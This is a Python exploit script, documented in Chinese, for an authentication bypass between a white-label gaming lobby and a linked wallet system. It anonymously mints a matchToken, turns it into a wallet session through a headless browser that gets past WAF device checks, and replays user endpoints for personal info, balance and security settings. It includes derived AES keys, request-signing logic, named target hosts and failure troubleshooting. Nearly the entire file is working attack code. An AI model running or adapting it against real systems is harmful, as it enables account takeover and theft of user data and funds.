#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 白标盘 -> Match 钱包 跨系统 SSO 认证绕过：匿名铸 matchToken 换钱包登录态

链路（5 步，全程零用户凭据）
  1) 匿名临时会话    POST {HALL}/hall/api/member/temporaryAccountLogin%0a
                     -> code=1, data.account_type=10, data.session_key, data.username(uid)
  2) 匿名读签密钥    POST {HALL}/hall/api/finance/pay/NOPayList
                     -> code=1, data.signKey, data.list[].merchAgentId
  3) 签名建单铸票    POST {HALL}/hall/api/finance/pay/wallet/no/buy
                     -> code=1, data.buyUrl 内嵌 matchToken=<32hex>, data.userAccount
  4) 换钱包登录态    （真浏览器）GET {GAME}/h5/landing?lang=zh_CN&matchToken=<token>
                     App 自动 POST {GAME}/v1/match/autoLogin {"matchToken":"<token>"}
                     -> HTTP200 {"code":2000,"data":{"token":"<钱包会话token>"}}
  5) 复放钱包接口    GET {GAME}/v1/user/check、/v1/user/getPersonalInfo
                     POST {GAME}/v1/order/payment/balance

前置条件
  * /hall 网关可达；已知 siteCode（租户号）与 currency（该租户启用币种）
  * staticToken 可匿名取得：GET /hall/api/gohal/getSysInfo?os_type=4 的 data.token，
    前端 bundle 里也是常量。它不是用户凭据，是平台级公开值。
  * 网关信封 AES-128-CBC：k1 = md5(static + md5hex(static))[2:18]，IV=5421698523412578，
    zeroPad，base64。会话信封：k2 = md5(session_key + uid)[:16]，同 IV/填充。
  * 第 4 步必须有真浏览器（Playwright chromium）。纯 curl 打开 landing 缺 acw_tc /
    geeGuard 设备 cookie，autoLogin 回 -1001。
  * 本机若有系统代理：requests 必须 trust_env=False，否则代理页会造出假 200。

判据
  * 第 3 步 data.buyUrl 出现 matchToken=<32hex> 且 userAccount 非空
  * 第 4 步 autoLogin HTTP200 + code=2000 + data.token 非空
  * 第 5 步 /v1/user/check 回 code=2000（不是 2009）

失败时的常见原因
  * code=2009「为保障您的账号安全，请先登录」
      -> matchToken 已过期/已被消费。必须现铸现用；一次流程只换一次，重放必失效。
  * HTTP200 但 code=-1001 / 空响应
      -> 没走真浏览器，缺设备/WAF cookie（acw_tc 等）。
  * temporaryAccountLogin 的 account_type != 10
      -> 该租户 loginRegister.temporaryAccountH5 未开，换租户。
  * NOPayList code != 1 或 signKey 为空
      -> 该租户无支付通道配置；不要硬编码默认 signKey。
  * wallet/no/buy 回 318005 / 4020 / 签名错误
      -> time 未用服务端时间（GET /getServerTime?t=<ms>），或 sign 参数排序不对，
         或 Sign-key 头不是 signKey 的后 4 位。
  * 网关整体回 410099 或 code=0
      -> 设备态统一拦截；改走 /hall/api/gohal/bffApi 代调，或换落地域名。

用法
  python3 wg_lobby_matchtoken_sso.py --hall https://<cf> --site 1090 --currency CNY \
      --game https://game-a80801.qb8.app [--static <staticToken>] [--proxy http://127.0.0.1:21103]
  # 已有 fresh matchToken，只做第 4-5 步：
  python3 wg_lobby_matchtoken_sso.py --game https://game-a80801.qb8.app --skip-mint \
      --match-token <32hex> [--proxy ...]
  # 已有钱包含话 token，只复放第 5 步：
  python3 wg_lobby_matchtoken_sso.py --game https://game-a80801.qb8.app \
      --replay-token <token> --acw-tc <acw_tc值>
"""
import argparse, base64, hashlib, json, os, sys, time, uuid

import requests
import urllib3

urllib3.disable_warnings()
from Crypto.Cipher import AES

IV = b"5421698523412578"
UA = os.environ.get("ARTEX_UA") or (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)


def md5(s: str) -> str:
    return hashlib.md5(s.encode()).hexdigest()


def k1(static: str) -> bytes:
    """网关匿名信封密钥（由公开 staticToken 派生）"""
    return md5(static + md5(static))[2:18].encode()


def k2(session_key: str, uid) -> bytes:
    """会话信封密钥"""
    return md5(str(session_key) + str(uid))[:16].encode()


def enc(obj, key: bytes) -> str:
    raw = json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode()
    raw += b"\x00" * ((-len(raw)) % 16)          # zeroPad
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()


def dec(body: str, key: bytes):
    raw = AES.new(key, AES.MODE_CBC, IV).decrypt(
        base64.b64decode(body + "=" * ((4 - len(body) % 4) % 4))
    )
    return raw.rstrip(b"\x00").decode("utf-8", "replace")


def parse(resp, key: bytes):
    t = resp.text.strip()
    if not t:
        return {}
    if t.startswith("{"):
        try:
            return resp.json()
        except Exception:
            return {"_raw": t[:400]}
    try:
        return json.loads(dec(t, key))
    except Exception as e:
        return {"_raw": t[:400], "_err": str(e), "_http": resp.status_code}


def sign_obj(obj: dict, key: str) -> str:
    """sign = md5(业务参数按 key 排序 a=b&c=d & key=<signKey>)"""
    s = "&".join("%s=%s" % (k, obj[k]) for k in sorted(obj.keys()))
    return md5(s + "&key=" + key)


class Hall:
    def __init__(self, base, site, cur, static=None):
        self.base, self.site, self.cur = base.rstrip("/"), str(site), str(cur)
        self.s = requests.Session()
        self.s.trust_env = False
        self.s.verify = False
        self.s.headers.update({"User-Agent": UA})
        self.static = static or self.get_sysinfo_token()

    def get_sysinfo_token(self) -> str:
        r = self.s.get(
            self.base + "/hall/api/gohal/getSysInfo",
            params={"os_type": 4},
            headers={"siteCode": self.site, "currency": self.cur},
            timeout=20,
        )
        j = r.json()
        tok = ((j.get("data") or {}).get("token") or "").strip()
        if not tok:
            sys.exit("[!] getSysInfo 未返回 data.token；用 --static 手工指定")
        return tok

    def hdr(self, token, extra=None):
        h = {
            "siteCode": self.site,
            "currency": self.cur,
            "token": token,
            "x-data-mode": "chipher",
            "x-version": "9",
            "platformType": "5",
            "language": "zh-CN",
            "Content-Type": "text/plain",
            "domain": self.base.split("//", 1)[1],
        }
        if extra:
            h.update(extra)
        return h

    def srvtime(self) -> int:
        r = self.s.get(
            self.base + "/getServerTime", params={"t": str(int(time.time() * 1000))}, timeout=15
        )
        return int(float(r.json()["getServerTime"]))

    def temp_login(self):
        body = {
            "domain": self.base, "clientType": 5, "os_type": 4, "platformType": "1001",
            "fromClub": 2, "token": self.static, "version": 9, "currency": self.cur,
            "time": int(time.time()), "registerLink": self.base + "/",
            "localUserid": uuid.uuid4().hex[:10],
            "localUsername": "try" + uuid.uuid4().hex[:10],
            "agent_type": 2, "agent_code": "1",
        }
        dev = str(uuid.uuid4())
        r = self.s.post(
            self.base + "/hall/api/member/temporaryAccountLogin%0a",
            headers=self.hdr(self.static, {"device": dev}),
            data=enc(body, k1(self.static)),
            timeout=25,
        )
        j = parse(r, k1(self.static))
        d = j.get("data") or {}
        print("[1] temporaryAccountLogin code=%s account_type=%s uid=%s"
              % (j.get("code"), d.get("account_type"), d.get("username")))
        if str(d.get("account_type")) != "10" or not d.get("session_key"):
            print("    [!] 未拿到 account_type=10 临时会话，该租户可能未开 temporaryAccountH5")
        return {"uid": d.get("username"), "sk": d.get("session_key"), "dev": dev, "raw": j}


def run(hall: Hall, game: str, amount="1"):
    d = hall.temp_login()
    uid, sk = d["uid"], d["sk"]
    if not sk:
        sys.exit("[!] 无 session_key，终止")

    key1 = k1(hall.static)
    key = k2(sk, uid)
    sess_hdr = {
        "device": str(uuid.uuid4()),
        "x-object-id": json.dumps({"uid": str(uid)}),
        "UserId": str(uid),
    }

    # 2) NOPayList -> signKey / merchAgentId
    r = hall.s.post(
        hall.base + "/hall/api/finance/pay/NOPayList",
        headers=hall.hdr(hall.static),
        data=enc({}, key1),
        timeout=30,
    )
    np = parse(r, key1)
    data = np.get("data") or {}
    sign_key = data.get("signKey") or ""
    chans = data.get("list") or []
    mid = str(chans[0].get("merchAgentId")) if chans else ""
    print("[2] NOPayList code=%s signKey=%s merchAgentId=%s chans=%d"
          % (np.get("code"), sign_key[:6] + "***" if sign_key else "", mid, len(chans)))
    if not sign_key or not mid:
        sys.exit("[!] 无 signKey/merchAgentId，该租户无支付通道配置")

    # 3) wallet/no/buy -> buyUrl(matchToken)
    body = {
        "siteCode": hall.site, "merchantId": mid, "time": hall.srvtime(),
        "userId": str(uid), "amount": str(amount),
    }
    body["sign"] = sign_obj(body, sign_key)
    h = hall.hdr(sk, dict(sess_hdr))
    h["Sign-key"] = sign_key[-4:]
    h["Web-Version"] = "9"
    r = hall.s.post(
        hall.base + "/hall/api/finance/pay/wallet/no/buy",
        headers=h, data=enc(body, key), timeout=30,
    )
    buy = parse(r, key)
    bd = buy.get("data") or {}
    buy_url = bd.get("buyUrl") or ""
    print("[3] wallet/no/buy code=%s userAccount=%s" % (buy.get("code"), bd.get("userAccount")))
    print("    buyUrl=%s" % buy_url[:200])
    if "matchToken=" not in buy_url:
        sys.exit("[!] buyUrl 无 matchToken（check sign / time / Sign-key）")
    match_token = buy_url.split("matchToken=")[1].split("&")[0]
    print("    matchToken=%s" % match_token)
    return match_token


def browser_exchange(game: str, match_token: str, proxy=None, wait_s=22):
    """真浏览器打开 landing，截获 /v1/match/autoLogin 回包，拿钱包含话 token"""
    from playwright.sync_api import sync_playwright

    game = game.rstrip("/")
    url = ("%s/h5/landing?lang=zh_CN&matchToken=%s&messageType=0&orderNo=&orderType=5"
           % (game, match_token))
    got = {}
    print("[4] browser open %s" % url)
    with sync_playwright() as p:
        b = p.chromium.launch(headless=True,
                              args=["--no-sandbox", "--disable-dev-shm-usage"])
        kw = {"ignore_https_errors": True,
              "user_agent": "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 "
                            "(KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36"}
        if proxy:
            kw["proxy"] = {"server": proxy}
        ctx = b.new_context(**kw)
        pg = ctx.new_page()

        def on_resp(r):
            if "/v1/match/autoLogin" in r.url:
                try:
                    got["body"] = r.text()
                except Exception as e:
                    got["err"] = str(e)

        pg.on("response", on_resp)
        try:
            pg.goto(url, wait_until="domcontentloaded", timeout=60000)
        except Exception as e:
            print("    goto err: %s" % e)
        time.sleep(wait_s)
        try:
            got["cookies"] = ctx.cookies()
            got["ls_token"] = pg.evaluate(
                "()=>localStorage.getItem('token')||''")
        except Exception:
            pass
        b.close()

    print("    autoLogin resp: %s" % (got.get("body", "<none>") or "")[:300])
    if not got.get("body"):
        return None, got
    j = json.loads(got["body"])
    if j.get("code") != 2000:
        print("    [!] code=%s（2009=票已过期/已用；-1001=缺设备 cookie）" % j.get("code"))
    return (j.get("data") or {}).get("token"), got


def replay(game: str, token: str, acw_tc=None, device_id=None):
    """用钱包含话 token 复放 /v1/* 用户接口"""
    game = game.rstrip("/")
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    if acw_tc:
        s.cookies.set("acw_tc", acw_tc)

    def h():
        return {
            "token": token, "apptype": "1", "clienttype": "3",
            "clientversion": "5.9.0", "language": "zh_CN",
            "deviceid": device_id or "E52F0801C135F0D407D2EABEA2639B69",
            "version": "v1", "x-request-id": str(uuid.uuid4()),
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json", "User-Agent": UA,
        }

    def call(method, path, body=None):
        try:
            if method == "POST":
                r = s.post(game + path, headers=h(),
                           data=json.dumps(body if body is not None else {}), timeout=20)
            else:
                r = s.get(game + path, headers=h(), timeout=20)
            return r.status_code, r.text
        except Exception as e:
            return "ERR", repr(e)

    print("[5] replay with token=%s..." % token[:12])
    for m, p, b in [
        ("GET", "/v1/user/check", None),
        ("GET", "/v1/user/getPersonalInfo", None),
        ("POST", "/v1/order/payment/balance", {}),
        ("GET", "/v1/user/ltoken/security/info", None),
        ("POST", "/v1/wallet/symbol/chain/list", {}),
    ]:
        sc, t = call(m, p, b)
        print("    %-4s %-36s -> %s %s" % (m, p, sc, str(t)[:220]))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--hall", help="白标站 /hall 网关，如 https://d28sv6t2zi4o72.cloudfront.net")
    ap.add_argument("--site", help="siteCode，如 1090")
    ap.add_argument("--currency", default="CNY", help="该租户启用币种，如 CNY/USDT")
    ap.add_argument("--static", default="", help="公开 staticToken（缺省自动 getSysInfo 取）")
    ap.add_argument("--game", required=True, help="钱包端，如 https://game-a80801.qb8.app")
    ap.add_argument("--amount", default="1", help="建单金额（默认 1）")
    ap.add_argument("--proxy", default="", help="浏览器代理，如 http://127.0.0.1:21103")
    ap.add_argument("--skip-mint", action="store_true", help="跳过 1-3 步，直接用 --match-token")
    ap.add_argument("--match-token", default="", help="已有的 fresh matchToken")
    ap.add_argument("--replay-token", default="", help="已有钱包含话 token，仅跑第 5 步")
    ap.add_argument("--acw-tc", default="", help="浏览器拿到的 acw_tc cookie（复放用）")
    args = ap.parse_args()

    if args.replay_token:
        replay(args.game, args.replay_token, args.acw_tc or None)
        return

    match_token = args.match_token
    if not args.skip_mint:
        if not (args.hall and args.site):
            sys.exit("--hall/--site 必填（或用 --skip-mint/--replay-token）")
        hall = Hall(args.hall, args.site, args.currency, args.static or None)
        match_token = run(hall, args.game, args.amount)
    if not match_token:
        sys.exit("没有 matchToken")

    token, got = browser_exchange(args.game, match_token, args.proxy or None)
    if not token:
        sys.exit("[!] 未取得钱包含话 token")
    print("[4] wallet session token=%s..." % token[:12])
    acw = ""
    for c in got.get("cookies") or []:
        if c.get("name") == "acw_tc":
            acw = c.get("value", "")
    replay(args.game, token, acw or None)


if __name__ == "__main__":
    main()